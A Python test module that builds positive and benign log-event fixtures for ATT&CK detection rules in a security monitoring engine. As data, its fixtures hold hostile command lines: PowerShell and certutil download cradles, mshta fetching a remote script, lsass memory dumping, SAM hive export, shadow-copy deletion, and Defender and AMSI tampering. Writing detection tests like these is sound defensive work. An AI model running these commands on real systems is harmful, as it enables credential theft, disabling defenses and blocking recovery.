"""Phase 1 ATT&CK fixtures: ``tests/fixtures/attacks/<rule_id>/{positive,benign}.json``.

Each fixture is a list of compact event specs plus an expectation. ``load_events`` turns
the specs into real collector payloads (event XML, syslog lines, watcher dicts) and runs
them through ``parse_record``, so fixtures exercise the parsers *and* the rules.

    {"expect": {"rule_id": "...", "count": 1, "severity": "HIGH", "techniques": ["T1110.003"]},
     "events": [{"kind": "windows", "t": 0, "event_id": 4625, "channel": "Security", "data": {...}}, ...]}

``python -m tests.attack_fixtures`` rewrites the JSON files from ``SPECS`` below.
"""
from __future__ import annotations

import html
import json
import time
from pathlib import Path
from typing import Any

from src.core.models import LogEvent
from src.engines.parsers import RawRecord, parse_record

FIXTURES = Path(__file__).parent / "fixtures" / "attacks"
T0 = 1_800_000_000.0          # 2027-01-15 (UTC): fixed, so replays are deterministic
SEC = "Security"
PS = "Microsoft-Windows-PowerShell/Operational"
SYSMON = "Microsoft-Windows-Sysmon/Operational"
SYSTEM = "System"
EVENTLOG = "Microsoft-Windows-Eventlog"
DEFENDER = "Microsoft-Windows-Windows Defender/Operational"
PROVIDERS = {SEC: "Microsoft-Windows-Security-Auditing", PS: "Microsoft-Windows-PowerShell",
             SYSMON: "Microsoft-Windows-Sysmon", SYSTEM: "Service Control Manager",
             DEFENDER: "Microsoft-Windows-Windows Defender"}


def _stamp(ts: float) -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(ts)) + f".{int(round(ts * 1000)) % 1000:03d}0000Z"


def win_xml(spec: dict[str, Any], record: int) -> str:
    ch = spec.get("channel", SEC)
    if "userdata" in spec:   # e.g. 1102 / 104: fields under <UserData><LogFileCleared>, not <EventData>
        fields = "".join(f"<{k}>{html.escape(str(v), quote=False)}</{k}>" for k, v in spec["userdata"].items())
        body = (f"<UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'>"
                f"{fields}</LogFileCleared></UserData>")
    else:
        data = "".join(f"<Data Name='{k}'>{html.escape(str(v), quote=False)}</Data>"
                       for k, v in spec.get("data", {}).items())
        body = f"<EventData>{data}</EventData>"
    provider = spec.get("provider") or PROVIDERS.get(ch, "Microsoft-Windows-Security-Auditing")
    return ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
            f"<Provider Name='{provider}'/>"
            f"<EventID>{spec['event_id']}</EventID><Level>{spec.get('level', 0)}</Level>"
            f"<TimeCreated SystemTime='{_stamp(T0 + spec.get('t', 0))}'/><EventRecordID>{record}</EventRecordID>"
            f"<Channel>{ch}</Channel><Computer>{spec.get('host', 'LAB-PC-04')}</Computer><Security/></System>"
            f"{body}</Event>")


def to_record(spec: dict[str, Any], i: int) -> RawRecord:
    kind = spec["kind"]
    if kind == "windows":
        return RawRecord(kind="windows", payload=win_xml(spec, 1000 + i), channel=spec.get("channel", SEC))
    if kind == "linux":
        return RawRecord(kind="linux", payload=spec["line"], channel="auth.log")
    if kind == "file":
        return RawRecord(kind="file", channel="watchdog", host=spec.get("host", "LAB-PC-04"),
                         payload={"event": "created", "path": spec["path"], "size": spec.get("size", 2048),
                                  "ts": T0 + spec.get("t", 0), "user": spec.get("user", "j.doe")})
    raise ValueError(f"unknown fixture kind {kind!r}")


def load_events(fixture: dict[str, Any]) -> list[LogEvent]:
    out = []
    for i, spec in enumerate(fixture["events"]):
        ev = parse_record(to_record(spec, i))
        if ev is not None:
            out.append(ev)
    return out


def load_fixture(rule_id: str, kind: str) -> dict[str, Any]:
    return json.loads((FIXTURES / rule_id / f"{kind}.json").read_text(encoding="utf-8"))


def all_rule_ids() -> list[str]:
    return sorted(p.name for p in FIXTURES.iterdir() if p.is_dir())


# ------------------------------------------------------------------------------------------ specs
def _fail(t: float, user: str, ip: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4625,
            "data": {"TargetUserName": user, "IpAddress": ip, "LogonType": "3", "SubStatus": "0xc000006a",
                     "ProcessId": "0x2a4", "ProcessName": "C:\\Windows\\System32\\lsass.exe"}}


def _logon(t: float, user: str, ip: str, logon_id: str, logon_type: str = "3") -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4624,
            "data": {"TargetUserName": user, "IpAddress": ip, "LogonType": logon_type, "TargetLogonId": logon_id,
                     "ProcessId": "0x0", "ProcessName": "-"}}


def _priv(t: float, user: str, logon_id: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4672,
            "data": {"SubjectUserName": user, "SubjectLogonId": logon_id, "PrivilegeList": "SeDebugPrivilege"}}


def _proc(t: float, image: str, cmd: str, parent: str = "C:\\Windows\\explorer.exe") -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4688,
            "data": {"SubjectUserName": "j.doe", "NewProcessId": "0x1f4c", "NewProcessName": image,
                     "CommandLine": cmd, "ParentProcessName": parent}}


def _script(t: float, text: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 4104, "channel": PS, "level": 5,
            "data": {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": text,
                     "ScriptBlockId": "6e2a5a0c-1111-4a2b-9c3d-0123456789ab"}}


def _task(t: float, name: str, command: str) -> dict[str, Any]:
    content = ("<?xml version='1.0' encoding='UTF-16'?><Task><Actions Context='Author'><Exec>"
               f"<Command>{command}</Command></Exec></Actions></Task>")
    return {"kind": "windows", "t": t, "event_id": 4698,
            "data": {"SubjectUserName": "j.doe", "TaskName": name, "TaskContent": content}}


def _sec(t: float, event_id: int, **data: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": event_id, "data": data}


def _service(t: float, name: str, image: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": 7045, "channel": SYSTEM, "level": 4,
            "data": {"ServiceName": name, "ImagePath": image, "ServiceType": "user mode service",
                     "StartType": "demand start", "AccountName": "LocalSystem"}}


def _cleared(t: float, event_id: int, channel: str, user: str = "j.doe", log: str | None = None,
             provider: str = EVENTLOG) -> dict[str, Any]:
    fields = {"SubjectUserSid": "S-1-5-21-1111111111-2222222222-3333333333-1001", "SubjectUserName": user,
              "SubjectDomainName": "LAB-PC-04", "SubjectLogonId": "0x3a1f2"}
    if log:
        fields.update(Channel=log, BackupPath="")
    return {"kind": "windows", "t": t, "event_id": event_id, "channel": channel, "provider": provider,
            "level": 4, "userdata": fields}


def _sudo_fail(stamp: str, user: str = "deploy", n: int = 3) -> dict[str, Any]:
    return {"kind": "linux", "line": f"Jan 15 {stamp} ubuntu-node-01 sudo:   {user} : {n} incorrect password attempts ;"
                                     f" TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/bin/bash"}


def _sysmon(t: float, event_id: int, **data: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": event_id, "channel": SYSMON, "level": 4,
            "data": {"UtcTime": "2027-01-15 08:00:00.000", **data}}


def _defender(t: float, event_id: int, **data: str) -> dict[str, Any]:
    return {"kind": "windows", "t": t, "event_id": event_id, "channel": DEFENDER, "level": 3,
            "data": {"Product Name": "Microsoft Defender Antivirus", "Product Version": "4.18.26110.10", **data}}


SYS32 = "C:\\Windows\\System32\\"
LSASS = SYS32 + "lsass.exe"


def _b64(script: str) -> str:
    import base64
    return base64.b64encode(script.encode("utf-16-le")).decode()


STARTUP = "C:\\Users\\j.doe\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"

SPECS: dict[str, dict[str, Any]] = {
    "BRUTE_FORCE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1110.001"]},
                     [_fail(i * 4, "j.doe", "10.0.0.50") for i in range(5)]),
        "benign": ({"count": 0}, [_fail(i * 30, "j.doe", "10.0.0.50") for i in range(4)]),
    },
    "PASSWORD_SPRAY_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1110.003"]},
                     [_fail(i * 30, u, "10.0.0.60") for i, u in
                      enumerate(["j.doe", "m.chen", "a.hassan", "svc_backup", "y.rabie"])]),
        "benign": ({"count": 0}, [_fail(i * 30, u, f"10.0.0.{61 + i}") for i, u in
                                  enumerate(["j.doe", "m.chen", "a.hassan", "svc_backup", "y.rabie"])]),
    },
    "VALID_ACCOUNT_SEQ_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1078", "T1110"]},
                     [_fail(i * 4, "j.doe", "10.0.0.70") for i in range(5)] + [_logon(80, "j.doe", "10.0.0.70", "0x51")]),
        "benign": ({"count": 0}, [_fail(i * 4, "j.doe", "10.0.0.70") for i in range(5)]
                   + [_logon(80, "j.doe", "10.0.0.71", "0x52")]),
    },
    "PRIV_LOGON_NEW_SRC_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1078"]},
                     [_logon(0, "j.admin", "10.0.0.80", "0x111"), _priv(0, "j.admin", "0x111"),
                      _priv(25 * 3600, "j.admin", "0x222"), _logon(25 * 3600, "j.admin", "10.0.0.81", "0x222")]),
        "benign": ({"count": 0}, [_logon(0, "j.admin", "10.0.0.80", "0x111"), _priv(0, "j.admin", "0x111"),
                                  _logon(3600, "j.admin", "10.0.0.82", "0x333"), _priv(3600, "j.admin", "0x333"),
                                  _logon(25 * 3600, "j.admin", "10.0.0.80", "0x222"),
                                  _priv(25 * 3600, "j.admin", "0x222")]),
    },
    "ENCODED_PS_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1059.001", "T1027"]},
                     [_proc(0, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                            f"powershell.exe -NoP -enc {_b64('Write-Output hello-from-fixture')}")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                                        'powershell.exe -NoProfile -Command "Get-Date"')]),
    },
    "SIGMA_PS_CRADLE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1059.001"]},
                     [_script(0, "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/stage.ps1')")]),
        "benign": ({"count": 0}, [_script(0, "$r = Invoke-WebRequest -Uri http://intranet/status -UseBasicParsing; "
                                             "Write-Host 'complex check' $r.StatusCode")]),
    },
    "SIGMA_OFFICE_SHELL_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1059", "T1204.002"]},
                     [{"kind": "windows", "t": 0, "event_id": 1, "channel": SYSMON, "level": 4,
                       "data": {"ProcessId": "4242", "Image": "C:\\Windows\\System32\\cmd.exe",
                                "CommandLine": "cmd.exe /c whoami",
                                "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                                "User": "LAB\\j.doe"}}]),
        "benign": ({"count": 0}, [{"kind": "windows", "t": 0, "event_id": 1, "channel": SYSMON, "level": 4,
                                   "data": {"ProcessId": "4243", "Image": "C:\\Windows\\System32\\cmd.exe",
                                            "CommandLine": "cmd.exe /c dir",
                                            "ParentImage": "C:\\Windows\\explorer.exe", "User": "LAB\\j.doe"}}]),
    },
    "SIGMA_SCHTASK_4698_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1053.005"]},
                     [_task(0, "\\Updater", "C:\\Users\\j.doe\\AppData\\Local\\Temp\\u.exe")]),
        "benign": ({"count": 0}, [_task(0, "\\Microsoft\\Windows\\UpdateOrchestrator\\Reboot",
                                        "C:\\Windows\\system32\\MusNotification.exe")]),
    },
    "SIGMA_SCHTASKS_CREATE_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1053.005"]},
                     [_proc(0, "C:\\Windows\\System32\\schtasks.exe",
                            "schtasks /create /tn CerberusFixture /tr calc.exe /sc onlogon")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\schtasks.exe",
                                        "schtasks /query /tn CerberusFixture")]),
    },
    "SIGMA_CRONTAB_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1053.003"]},
                     [{"kind": "linux", "line": "Jan 15 08:00:00 ubuntu-node-01 crontab[4242]: (deploy) REPLACE (deploy)"}]),
        "benign": ({"count": 0},
                   [{"kind": "linux", "line": "Jan 15 08:00:00 ubuntu-node-01 crontab[4243]: (deploy) LIST (deploy)"}]),
    },
    "SIGMA_RUNKEY_REG_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1547.001"]},
                     [_proc(0, "C:\\Windows\\System32\\reg.exe",
                            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /t REG_SZ "
                            "/d C:\\Users\\Public\\u.exe /f")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\reg.exe",
                                        "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")]),
    },
    "SIGMA_RUNKEY_PS_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1547.001"]},
                     [_script(0, "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' "
                                 "-Name upd -Value 'C:\\Users\\Public\\u.exe'")]),
        "benign": ({"count": 0}, [_script(0, "Get-ItemProperty -Path "
                                             "'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'")]),
    },
    "SIGMA_STARTUP_FILE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1547.001"]},
                     [{"kind": "file", "t": 0, "path": STARTUP + "updater.lnk"}]),
        "benign": ({"count": 0}, [{"kind": "file", "t": 0, "path": STARTUP + "desktop.ini"}]),
    },
    "TEMP_EXEC_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1105", "T1204.002"]},
                     [{"kind": "file", "t": 0, "path": "C:\\Temp\\setup_fixture.exe"}]),
        "benign": ({"count": 0}, [{"kind": "file", "t": 0, "path": "C:\\Temp\\notes.txt"}]),
    },
    "SIGMA_DOWNLOAD_CMD_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1105"]},
                     [_proc(0, "C:\\Windows\\System32\\certutil.exe",
                            "certutil.exe -urlcache -split -f http://10.0.0.5/a.exe C:\\Users\\Public\\a.exe")]),
        "benign": ({"count": 0}, [_proc(0, "C:\\Windows\\System32\\certutil.exe",
                                        "certutil.exe -hashfile C:\\Users\\Public\\a.exe SHA256")]),
    },
    "SIGMA_PS_DOWNLOAD_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1105"]},
                     [_script(0, "Invoke-WebRequest -Uri http://10.0.0.5/a.exe -OutFile $env:TEMP\\a.exe")]),
        "benign": ({"count": 0}, [_script(0, "Invoke-WebRequest -Uri http://intranet/health -UseBasicParsing")]),
    },
    # ---------------------------------------------------------------- Phase 5A
    "SIGMA_SEC_LOG_CLEARED_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1070.001"]},
                     [_cleared(0, 1102, SEC)]),
        "benign": ({"count": 0}, [_cleared(0, 1100, SEC)]),        # event log service shut down
    },
    "SIGMA_EVENTLOG_CLEARED_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1070.001"]},
                     [_cleared(0, 104, SYSTEM, log="Windows PowerShell")]),
        # same id, different System-log provider: must not be read as a log clear
        "benign": ({"count": 0}, [_cleared(0, 104, SYSTEM, log="Windows PowerShell",
                                           provider="Microsoft-Windows-Kernel-Power")]),
    },
    "SIGMA_AUDIT_POLICY_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1562.002"]},
                     [_sec(0, 4719, SubjectUserName="j.doe", SubjectLogonId="0x3a1f2", CategoryId="%%8274",
                           SubcategoryId="%%12801", SubcategoryGuid="{0cce921d-69ae-11d9-bed3-505054503030}",
                           AuditPolicyChanges="%%8448, %%8450")]),
        # Group Policy refresh by the computer account, turning auditing on
        "benign": ({"count": 0}, [_sec(0, 4719, SubjectUserName="LAB-PC-04$", SubjectLogonId="0x3e7",
                                       CategoryId="%%8274", SubcategoryId="%%12801",
                                       SubcategoryGuid="{0cce921d-69ae-11d9-bed3-505054503030}",
                                       AuditPolicyChanges="%%8449")]),
    },
    "SIGMA_SERVICE_SUSPICIOUS_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1543.003"]},
                     [_service(0, "WinUpdateHelper", "C:\\Users\\Public\\svc_update.exe")]),
        "benign": ({"count": 0}, [_service(0, "VBoxGuest", "C:\\Windows\\System32\\drivers\\VBoxGuest.sys")]),
    },
    "SIGMA_PSEXEC_SERVICE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1569.002", "T1021.002"]},
                     [_service(0, "PSEXESVC", "%SystemRoot%\\PSEXESVC.exe")]),
        "benign": ({"count": 0}, [_service(0, "gupdate", '"C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe" /svc')]),
    },
    "SIGMA_LOCAL_ACCOUNT_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1136.001"]},
                     [_sec(0, 4720, TargetUserName="cerberus-tmp", TargetDomainName="LAB-PC-04",
                           TargetSid="S-1-5-21-1111111111-2222222222-3333333333-1005", SubjectUserName="j.doe")]),
        "benign": ({"count": 0}, [_sec(0, 4720, TargetUserName="LAB-PC-09$", TargetDomainName="LAB",
                                       TargetSid="S-1-5-21-1111111111-2222222222-3333333333-2101",
                                       SubjectUserName="j.doe")]),
    },
    "SIGMA_PRIV_GROUP_ADD_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1098"]},
                     [_sec(0, 4732, TargetUserName="Administrators", TargetSid="S-1-5-32-544", MemberName="-",
                           MemberSid="S-1-5-21-1111111111-2222222222-3333333333-1005", SubjectUserName="j.doe")]),
        "benign": ({"count": 0}, [_sec(0, 4732, TargetUserName="Users", TargetSid="S-1-5-32-545", MemberName="-",
                                       MemberSid="S-1-5-21-1111111111-2222222222-3333333333-1005",
                                       SubjectUserName="j.doe")]),
    },
    "SIGMA_ACCOUNT_LOCKOUT_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1110"]},
                     [_sec(0, 4740, TargetUserName="m.chen", TargetDomainName="LAB", CallerComputerName="WS-22",
                           SubjectUserName="LAB-PC-04$")]),
        "benign": ({"count": 0}, [_sec(0, 4767, TargetUserName="m.chen", TargetDomainName="LAB",
                                       SubjectUserName="j.doe")]),   # account unlocked
    },
    "SIGMA_ADMIN_SHARE_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1021.002"]},
                     [_sec(0, 5140, SubjectUserName="j.doe", IpAddress="10.0.0.80", IpPort="49712",
                           ShareName="\\\\*\\ADMIN$", ShareLocalPath="\\??\\C:\\Windows")]),
        "benign": ({"count": 0}, [_sec(0, 5140, SubjectUserName="j.doe", IpAddress="10.0.0.80", IpPort="49713",
                                       ShareName="\\\\*\\IPC$", ShareLocalPath=""),
                                  _sec(5, 5140, SubjectUserName="j.doe", IpAddress="127.0.0.1", IpPort="49714",
                                       ShareName="\\\\*\\C$", ShareLocalPath="\\??\\C:\\")]),
    },
    "SIGMA_PS_OBFUSCATION_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1027"]},
                     [_script(0, "$c = -join ([char]87,[char]114,[char]105,[char]116,[char]101,[char]45,"
                                 "[char]72,[char]111,[char]115,[char]116); & $c 'fixture'")]),
        "benign": ({"count": 0}, [_script(0, "$parts = -join ('a', 'b', 'c'); Write-Host \"Line1`r`nLine2 $parts\";"
                                             " $first = [char]65")]),
    },
    "SIGMA_AMSI_TAMPER_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1562.001"]},
                     [_script(0, "$t = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')")]),
        "benign": ({"count": 0}, [_script(0, "Get-MpComputerStatus | Select-Object AMServiceEnabled, AntivirusEnabled;"
                                             " Set-ItemProperty -Path $key -Name EnableScriptBlockLogging -Value 1")]),
    },
    "SIGMA_DEFENDER_TAMPER_PS_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1562.001"]},
                     [_script(0, "Set-MpPreference -DisableRealtimeMonitoring $true")]),
        "benign": ({"count": 0}, [_script(0, "Set-MpPreference -DisableRealtimeMonitoring $false;"
                                             " Get-MpPreference | Select-Object ExclusionPath")]),
    },
    "SIGMA_SUDO_FAILURES_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1548.003"]},
                     [_sudo_fail("08:00:00"), _sudo_fail("08:01:10"), _sudo_fail("08:02:30")]),
        # two failures, then a third from another user: no single user reaches 3
        "benign": ({"count": 0}, [_sudo_fail("08:00:00"), _sudo_fail("08:01:10"),
                                  _sudo_fail("08:02:30", user="m.chen")]),
    },
    "SIGMA_LINUX_USER_CREATED_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1136.001"]},
                     [{"kind": "linux", "line": "Jan 15 08:00:00 ubuntu-node-01 useradd[5120]: new user: name=cerberus-tmp,"
                                                " UID=1002, GID=1002, home=/home/cerberus-tmp, shell=/bin/bash,"
                                                " from=/dev/pts/0"}]),
        "benign": ({"count": 0}, [{"kind": "linux", "line": "Jan 15 08:00:00 ubuntu-node-01 useradd[5120]: new group:"
                                                            " name=cerberus-tmp, GID=1002"}]),
    },
    # ---------------------------------------------------------------- Phase 5B
    "SIGMA_RECOVERY_INHIBIT_01": {
        "positive": ({"count": 1, "severity": "CRITICAL", "techniques": ["T1490"]},
                     [_proc(0, SYS32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")]),
        "benign": ({"count": 0}, [_proc(0, SYS32 + "vssadmin.exe", "vssadmin.exe list shadows"),
                                  _proc(5, SYS32 + "bcdedit.exe", "bcdedit.exe /enum")]),
    },
    "SIGMA_SAM_HIVE_SAVE_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1003.002"]},
                     [_proc(0, SYS32 + "reg.exe", "reg.exe save HKLM\\SAM C:\\Users\\Public\\sam.save")]),
        "benign": ({"count": 0}, [_proc(0, SYS32 + "reg.exe", "reg.exe export HKLM\\SYSTEM\\CurrentControlSet\\"
                                                              "Services\\Tcpip C:\\Temp\\tcpip.reg")]),
    },
    "SIGMA_LSASS_ACCESS_01": {
        "positive": ({"count": 1, "severity": "CRITICAL", "techniques": ["T1003.001"]},
                     [_sysmon(0, 10, SourceProcessId="4120", SourceImage="C:\\Users\\Public\\tool.exe",
                              TargetProcessId="624", TargetImage=LSASS, GrantedAccess="0x1010",
                              SourceUser="LAB\\j.doe", TargetUser="NT AUTHORITY\\SYSTEM")]),
        "benign": ({"count": 0}, [_sysmon(0, 10, SourceProcessId="912", SourceImage=SYS32 + "svchost.exe",
                                          TargetProcessId="624", TargetImage=LSASS, GrantedAccess="0x1410",
                                          SourceUser="NT AUTHORITY\\SYSTEM"),
                                  _sysmon(5, 10, SourceProcessId="4121", SourceImage="C:\\Users\\Public\\tool.exe",
                                          TargetProcessId="700", TargetImage=SYS32 + "notepad.exe",
                                          GrantedAccess="0x1010", SourceUser="LAB\\j.doe")]),
    },
    "SIGMA_LSASS_DUMP_CMD_01": {
        "positive": ({"count": 1, "severity": "CRITICAL", "techniques": ["T1003.001"]},
                     [_proc(0, SYS32 + "rundll32.exe",
                            "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\l.dmp full")]),
        "benign": ({"count": 0}, [_proc(0, SYS32 + "rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl")]),
    },
    "SIGMA_RUNKEY_SYSMON_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1547.001"]},
                     [_sysmon(0, 13, EventType="SetValue", ProcessId="5120", Image=SYS32 + "reg.exe",
                              TargetObject="HKU\\S-1-5-21-1111111111-2222222222-3333333333-1001\\Software\\"
                                           "Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                              Details="C:\\Users\\Public\\upd.exe", User="LAB\\j.doe")]),
        "benign": ({"count": 0}, [_sysmon(0, 13, EventType="SetValue", ProcessId="2210",
                                          Image="C:\\Windows\\explorer.exe",
                                          TargetObject="HKU\\S-1-5-21-1111111111-2222222222-3333333333-1001\\"
                                                       "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\"
                                                       "RecentDocs\\.txt", Details="Binary Data",
                                          User="LAB\\j.doe")]),
    },
    "SIGMA_RECON_BURST_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1087", "T1069", "T1082", "T1016"]},
                     [_proc(0, SYS32 + "whoami.exe", "whoami /all"),
                      _proc(20, SYS32 + "net.exe", "net localgroup administrators"),
                      _proc(20.1, SYS32 + "net1.exe", "C:\\Windows\\system32\\net1 localgroup administrators",
                            parent=SYS32 + "net.exe"),
                      _proc(45, SYS32 + "systeminfo.exe", "systeminfo"),
                      _proc(70, SYS32 + "ipconfig.exe", "ipconfig /all")]),
        # three programs; net1.exe started by net.exe is the same command, not a fourth one
        "benign": ({"count": 0}, [_proc(0, SYS32 + "whoami.exe", "whoami"),
                                  _proc(20, SYS32 + "net.exe", "net use"),
                                  _proc(20.1, SYS32 + "net1.exe", "C:\\Windows\\system32\\net1 use",
                                        parent=SYS32 + "net.exe"),
                                  _proc(45, SYS32 + "ipconfig.exe", "ipconfig /all")]),
    },
    "SIGMA_LOLBIN_PROXY_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1218", "T1140"]},
                     [_proc(0, SYS32 + "mshta.exe", "mshta.exe https://10.0.0.5/update.hta")]),
        "benign": ({"count": 0}, [_proc(0, SYS32 + "mshta.exe", "mshta.exe \"C:\\Program Files\\Vendor\\help.hta\""),
                                  _proc(5, SYS32 + "certutil.exe", "certutil.exe -hashfile C:\\Temp\\a.zip SHA256")]),
    },
    "SIGMA_SCRIPT_USER_FOLDER_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1059.005", "T1059.007"]},
                     [_proc(0, SYS32 + "wscript.exe", "wscript.exe C:\\Users\\j.doe\\Downloads\\invoice_0115.js")]),
        "benign": ({"count": 0}, [_proc(0, SYS32 + "cscript.exe", "cscript.exe C:\\Windows\\System32\\slmgr.vbs /dli")]),
    },
    "SIGMA_SCRIPT_HOST_NET_01": {
        "positive": ({"count": 1, "severity": "MEDIUM", "techniques": ["T1071.001"]},
                     [_sysmon(0, 3, Image=SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", ProcessId="6120",
                              User="LAB\\j.doe", Protocol="tcp", SourceIp="10.0.0.24", SourcePort="51544",
                              DestinationIp="203.0.113.7", DestinationPort="443")]),
        "benign": ({"count": 0}, [_sysmon(0, 3, Image=SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe",
                                          ProcessId="6121", User="LAB\\j.doe", Protocol="tcp", SourceIp="10.0.0.24",
                                          SourcePort="51545", DestinationIp="10.0.0.5", DestinationPort="5985"),
                                  _sysmon(5, 3, Image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                                          ProcessId="7000", User="LAB\\j.doe", Protocol="tcp", SourceIp="10.0.0.24",
                                          SourcePort="51546", DestinationIp="203.0.113.7", DestinationPort="443")]),
    },
    "SIGMA_DEFENDER_DISABLED_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1562.001"]},
                     [_defender(0, 5007, **{"Old Value": "", "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\"
                                                                         "Exclusions\\Paths\\C:\\Users\\Public = 0x0"})]),
        # routine changes seen on a real host: config hash, network sensor setting
        "benign": ({"count": 0}, [_defender(0, 5007, **{"Old Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\"
                                                                    "CoreService\\WdConfigHash = 0x4F995030",
                                                       "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\"
                                                                    "CoreService\\WdConfigHash = 0x1B0F65D5"}),
                                  _defender(5, 5007, **{"Old Value": "",
                                                       "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\"
                                                                    "NIS\\Consumers\\IPS\\DisableBmNetworkSensor = 0x0"})]),
    },
    "SIGMA_DEFENDER_DETECTION_01": {
        "positive": ({"count": 1, "severity": "HIGH", "techniques": ["T1204.002"]},
                     [_defender(0, 1116, **{"Threat Name": "Virus:DOS/EICAR_Test_File", "Severity Name": "Severe",
                                            "Category Name": "Virus",
                                            "Path": "file:_C:\\Users\\j.doe\\Downloads\\eicar_fixture.com",
                                            "Detection User": "LAB\\j.doe", "Process Name": "C:\\Windows\\explorer.exe"}),
                      _defender(3, 1117, **{"Threat Name": "Virus:DOS/EICAR_Test_File", "Severity Name": "Severe",
                                            "Category Name": "Virus", "Action Name": "Quarantine",
                                            "Path": "file:_C:\\Users\\j.doe\\Downloads\\eicar_fixture.com",
                                            "Detection User": "LAB\\j.doe", "Process Name": "C:\\Windows\\explorer.exe"})]),
        "benign": ({"count": 0}, [_defender(0, 2000, **{"Current security intelligence Version": "1.441.512.0"})]),
    },
}


def write_fixtures() -> None:
    for rule_id, kinds in SPECS.items():
        d = FIXTURES / rule_id
        d.mkdir(parents=True, exist_ok=True)
        for kind, (expect, events) in kinds.items():
            body = {"rule_id": rule_id, "expect": {"rule_id": rule_id, **expect}, "events": events}
            (d / f"{kind}.json").write_text(json.dumps(body, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")


if __name__ == "__main__":
    write_fixtures()
    print(f"wrote {sum(len(k) for k in SPECS.values())} fixtures under {FIXTURES}")
